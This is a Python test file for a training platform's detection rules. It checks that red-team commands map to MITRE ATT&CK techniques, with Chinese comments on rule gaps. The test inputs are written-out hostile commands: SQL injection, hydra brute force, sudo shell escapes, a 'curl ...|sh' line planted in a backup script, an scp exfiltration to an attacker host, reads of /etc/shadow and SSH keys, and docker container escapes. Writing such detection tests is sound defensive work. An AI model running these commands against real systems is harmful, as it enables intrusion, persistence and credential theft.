from datetime import datetime, timedelta, timezone

from rbcollector.detections import DETECTION_RULES, classify_technique, evaluate_detections

BASE = datetime(2026, 8, 17, 11, 0, 0, tzinfo=timezone.utc)


def _red(event_id: str, offset_s: float = 0, source_ip: str = "10.0.0.10", message: str | None = None, destination: str | None = None):
    return {
        "event_id": event_id,
        "team": "red",
        "observed_at": (BASE + timedelta(seconds=offset_s)).isoformat(),
        "source_ip": source_ip,
        "destination": destination,
        "event_type": "red.action",
        "message": message,
    }


def test_classify_technique_matches_message_keyword():
    tag = classify_technique(_red("e1", message="sqlmap -u http://10.0.0.20/product?id=1 --dbs"))
    assert tag == {"rule_id": "sqli-injection-burst", "technique": "T1190", "severity": "medium"}


def test_classify_technique_no_match_returns_none():
    assert classify_technique(_red("e1", message="ls -la")) is None


def test_single_zero_threshold_event_fires():
    events = [_red("e1", message="sqlmap -u http://10.0.0.20/product?id=1 --dbs")]
    hits = evaluate_detections(events)
    assert hits["e1"]["technique"] == "T1190"


def test_manual_sqli_payload_matches_target_variant():
    tag = classify_technique(_red("e1", message="curl \"http://10.0.0.20/product?id=1' union select null,null--\""))
    assert tag == {"rule_id": "sqli-injection-burst-target", "technique": "T1190", "severity": "medium"}


def test_ssh_brute_force_below_threshold_does_not_fire():
    """ssh-brute-force 門檻是 60 秒窗內 > 1 次；只呼叫一次 hydra 不該被
    判定為偵測（單次可能只是測試連線）。"""
    events = [_red("e0", message="hydra -l admin -P wordlist.txt ssh://10.0.0.10")]
    hits = evaluate_detections(events)
    assert hits == {}


def test_ssh_brute_force_above_threshold_fires_for_members_within_window():
    events = [
        _red(f"e{i}", offset_s=i, message="hydra -l admin -P wordlist.txt ssh://10.0.0.10")
        for i in range(2)
    ]
    hits = evaluate_detections(events)
    # 第 2 次呼叫（索引 1）是跨過 >1 門檻的那一筆
    assert "e1" in hits
    assert hits["e1"]["rule_id"] == "ssh-brute-force"


def test_different_source_ips_bucket_independently():
    events = [_red("a0", source_ip="10.0.0.10", message="hydra -l admin -P wordlist.txt ssh://10.0.0.10")]
    events += [_red("b0", source_ip="10.0.0.20", message="hydra -l admin -P wordlist.txt ssh://10.0.0.10")]
    hits = evaluate_detections(events)
    # 兩個 source_ip 各自都只呼叫一次，沒跨過 >1 門檻
    assert hits == {}


def test_local_privesc_matches_sudo_find():
    tag = classify_technique(_red("e1", message="sudo find / -perm -4000 -exec /bin/sh \\; -quit"))
    assert tag["technique"] == "T1548"


def test_local_privesc_matches_sudo_vim():
    """issue #65：對照 checker.py 才發現 Metis 藍隊第 03 關真實漏洞是
    sudo vim 的 GTFOBins 逃殼（NOPASSWD vim），原本只認 sudo+find 抓不到。"""
    tag = classify_technique(_red("e1", message="sudo vim -c ':!/bin/sh' /etc/hosts"))
    assert tag["technique"] == "T1548"
    assert tag["rule_id"] == "local-privesc-target"


def test_cron_persistence_matches_crontab():
    tag = classify_technique(_red("e1", message="echo '* * * * * /tmp/backdoor.sh' >> /etc/cron.d/root-task"))
    assert tag["technique"] == "T1053"


def test_cron_persistence_matches_backup_script():
    """issue #65：Metis 藍隊第 05 關真實漏洞是 /opt/scripts/system_backup.sh
    權限過寬，直接改這支腳本不會出現 crontab 字樣，原本的規則抓不到。"""
    tag = classify_technique(_red("e1", message="echo 'curl http://45.33.1.20/x|sh' >> /opt/scripts/system_backup.sh"))
    assert tag["technique"] == "T1053"
    assert tag["rule_id"] == "cron-persistence-target"


def test_account_discovery_gap_preserved_below_threshold():
    """刻意留白的偵測落差：窗內掃不到 6 個 student_id 不該被判讀成
    account-discovery——搬遷時不能「順手補齊」這個判定。"""
    events = [
        _red(f"e{i}", offset_s=i, destination=f"/students/{i}")
        for i in range(4)
    ]
    hits = evaluate_detections(events)
    assert hits == {}


def test_account_discovery_above_threshold_fires_across_different_ids():
    """掃很多不同 id（同一路徑前綴）要落進同一個分桶——用完全比對會漏掉
    這個情境，這是這版改用 startswith 的原因。"""
    events = [
        _red(f"e{i}", offset_s=i, destination=f"/students/{i}")
        for i in range(6)
    ]
    hits = evaluate_detections(events)
    assert "e5" in hits
    assert hits["e5"]["rule_id"] == "account-discovery-target"


def test_egress_anomaly_only_flags_metadata_probe_not_credential_use():
    """刻意留白的偵測落差：打雲端 metadata endpoint 會命中；但「這樣讀到
    的憑證被實際使用」沒有對應信號，規則清單裡本來就沒有能比對到這種情況
    的規則——是設計上的落差，不是漏寫。"""
    tag = classify_technique(_red("e1", message="curl http://169.254.169.254/latest/meta-data/iam/security-credentials/"))
    assert tag["technique"] == "T1552"
    assert classify_technique(_red("e2", message="aws s3 ls --profile stolen-creds")) is None


def test_webshell_upload_matches_arbitrary_filename_with_script_extension():
    """issue #53 後續：原本只認字面上的「webshell」，拿真實 curl -F 上傳
    語法測過發現漏抓——攻擊者真的取名叫 shell.php／cmd.php，不會真的取名
    webshell.php。改用 regex 認 `@任意檔名.php/.jsp/.asp/.aspx`。"""
    tag = classify_technique(_red("e1", message="curl -F 'file=@shell.php' http://10.0.0.20/upload"))
    assert tag["technique"] == "T1505"
    assert tag["rule_id"] == "webshell-upload-target"


def test_webshell_upload_still_matches_literal_webshell_keyword():
    """放寬規則不能讓原本就會命中的情境失效。"""
    tag = classify_technique(_red("e1", message="curl -F 'file=@webshell.php' http://10.0.0.20/upload"))
    assert tag["technique"] == "T1505"


def test_webshell_upload_does_not_match_unrelated_php_mention():
    """只提到 .php 但不是 curl -F 上傳語法（沒有 @檔名 結構）不該命中，
    避免規則放太寬變成只要出現 .php 就誤判。"""
    assert classify_technique(_red("e1", message="cat /var/www/html/index.php")) is None


def test_port_scan_matches_nmap():
    """issue #53 後續：T1595 前端標籤存在但原本沒有任何規則會產生它，
    實測 nmap 掃描全部落進未分類攻擊，補上這條。"""
    tag = classify_technique(_red("e1", message="nmap -sS -sV -p- 10.0.0.0/24"))
    assert tag == {"rule_id": "port-scan-target", "technique": "T1595", "severity": "medium"}


def test_lateral_movement_matches_ssh_with_target():
    """issue #53 後續：T1021 同樣是前端有標籤、規則掛零的缺口。"""
    tag = classify_technique(_red("e1", message="ssh root@10.0.0.30"))
    assert tag == {"rule_id": "lateral-movement-target", "technique": "T1021", "severity": "medium"}


def test_lateral_movement_does_not_match_hydra_ssh_uri_syntax():
    """hydra 打 SSH 用的是 `ssh://`（沒有空白），跟橫向移動打 `ssh 目標`
    （有尾隨空白）語法不同，predicate 層級就不該命中 lateral-movement——
    用 classify_technique（不套門檻）單獨驗證這一點：命中的話應該是排在
    前面的 ssh-brute-force，不是 lateral-movement-target。"""
    tag = classify_technique(_red("e1", message="hydra -l admin -P wordlist.txt ssh://10.0.0.10"))
    assert tag["rule_id"] == "ssh-brute-force"

    # evaluate_detections 套了門檻（單次呼叫不夠），兩條規則都不該命中。
    events = [_red("e1", message="hydra -l admin -P wordlist.txt ssh://10.0.0.10")]
    assert evaluate_detections(events) == {}


def test_exfiltration_matches_scp():
    """issue #53 後續：T1048 同樣是前端有標籤、規則掛零的缺口。"""
    tag = classify_technique(_red("e1", message="scp /tmp/secrets.txt attacker@45.33.1.1:/tmp/"))
    assert tag == {"rule_id": "exfiltration-target", "technique": "T1048", "severity": "high"}


def test_sensitive_file_matches_env():
    """issue #53 後續：對照藍隊教練手冊 vuln1（.env 權限修復）發現漏接。
    issue #65 後續：從 falco-sensitive-file 拆成獨立規則，方便對應
    checker.py 的 vuln1_env_exposure 做結構化比對。"""
    tag = classify_technique(_red("e1", message="cat /var/www/html/.env"))
    assert tag["technique"] == "T1005"
    assert tag["rule_id"] == "env-exposure-target"


def test_sensitive_file_matches_shadow_file():
    """issue #65：從 falco-sensitive-file 拆成獨立規則，對應
    checker.py 的 vuln2_shadow_perm。"""
    tag = classify_technique(_red("e1", message="cat /etc/shadow"))
    assert tag["technique"] == "T1005"
    assert tag["rule_id"] == "shadow-permission-target"


def test_sensitive_file_generic_credential_files_have_no_check_mapping():
    """id_rsa／db_password 是泛用的憑證檔案讀取，不是這個場地設計的特定
    漏洞，維持在 falco-sensitive-file、沒有 related_check_ids。"""
    tag = classify_technique(_red("e1", message="cat ~/.ssh/id_rsa"))
    assert tag["rule_id"] == "falco-sensitive-file"


def test_sensitive_file_matches_internal_hosts_query():
    """issue #65：舊註解聲稱涵蓋第 04 關（DB 存明文內網 SSH 憑證），但對照
    checker.py 的 check_db_creds_cleaned() 才發現真的攻擊是查詢
    campus_db.internal_hosts 這張表，原本關鍵字清單完全抓不到，是聲稱
    涵蓋、實際沒涵蓋的落差。"""
    tag = classify_technique(
        _red("e1", message="mysql -uroot -p... -e 'select * from campus_db.internal_hosts;'")
    )
    assert tag["technique"] == "T1005"
    assert tag["rule_id"] == "db-creds-query-target"


def test_container_escape_matches_docker_socket():
    """issue #53 後續：對照藍隊教練手冊 vuln7（docker socket 逃逸修復，
    checker.py 隱藏加分題）發現原本完全沒有規則涵蓋。"""
    tag = classify_technique(_red("e1", message="docker -H unix:///var/run/docker.sock run -v /:/host -it alpine chroot /host sh"))
    assert tag == {"rule_id": "container-escape-target", "technique": "T1611", "severity": "high"}


def test_container_escape_matches_privileged_flag():
    tag = classify_technique(_red("e1", message="docker run --privileged -v /var/run/docker.sock:/var/run/docker.sock alpine sh"))
    assert tag["technique"] == "T1611"


def test_container_escape_matches_root_mount():
    """不靠字面上的 docker.sock／--privileged，光靠掛載根目錄的語法也要
    抓得到——這是 GTFOBins docker 逃逸手法的另一種常見寫法。"""
    tag = classify_technique(_red("e1", message="docker run -v /:/host --rm -it alpine chroot /host sh"))
    assert tag["technique"] == "T1611"


def test_container_escape_does_not_match_normal_docker_exec():
    """一般的 `docker exec` 進到既有容器（橫向移動，T1021）跟掛載宿主機
    逃出容器（T1611）是完全不同的語法/意圖，不該互搶命中——這筆應該命中
    lateral-movement-target，不是 container-escape-target。"""
    tag = classify_technique(_red("e1", message="docker exec -it blue-b-01 bash"))
    assert tag["rule_id"] == "lateral-movement-target"
    assert tag["technique"] == "T1021"


def test_related_check_ids_mapping_locked():
    """issue #65：鎖住技術↔checker.py check 對照表，避免以後改規則時
    不小心弄丟或改錯這個對應關係（每項都對照 checker.py 的 CHECKS 清單
    逐條核對過，不是憑印象編的）。沒列在這裡的規則都該是空 tuple——
    checker.py 的 7 項檢查裡沒有對應的修補項目可以驗證。"""
    expected = {
        "env-exposure-target": ("vuln1",),
        "shadow-permission-target": ("vuln2",),
        "local-privesc-target": ("vuln3",),
        "db-creds-query-target": ("vuln4",),
        "cron-persistence-target": ("vuln5",),
        "webshell-upload-target": ("vuln6",),
        "container-escape-target": ("vuln7",),
    }
    actual = {r.id: r.related_check_ids for r in DETECTION_RULES if r.related_check_ids}
    assert actual == expected
